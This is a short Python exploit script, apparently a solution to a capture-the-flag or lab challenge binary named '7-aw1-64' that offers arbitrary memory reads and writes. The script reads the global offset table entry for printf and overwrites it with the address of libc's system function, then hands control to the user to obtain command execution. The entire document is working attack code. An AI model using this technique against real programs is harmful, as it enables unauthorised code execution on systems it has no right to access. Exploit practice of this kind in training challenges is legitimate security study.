#!/usr/bin/env python3
from util import *

path = './7-aw1-64'

p = P(path, env={'PATH': '.:/bin'})
e = ELF(path)
libc = e.libc

p.sendlineafter(b'How many bytes do you want to read', b'8')
p.sendlineafter(b'What is the address that you want to read', hex(e.got['printf']).encode())
p.recvline_contains(b'Reading 8 bytes from')
p.sendlineafter(b'How many bytes do you want to write', b'0')
p.sendlineafter(b'What is the address that you want to write', hex(e.got['printf']).encode())
p.sendline(p64(libc.symbols['system']))

p.normal()

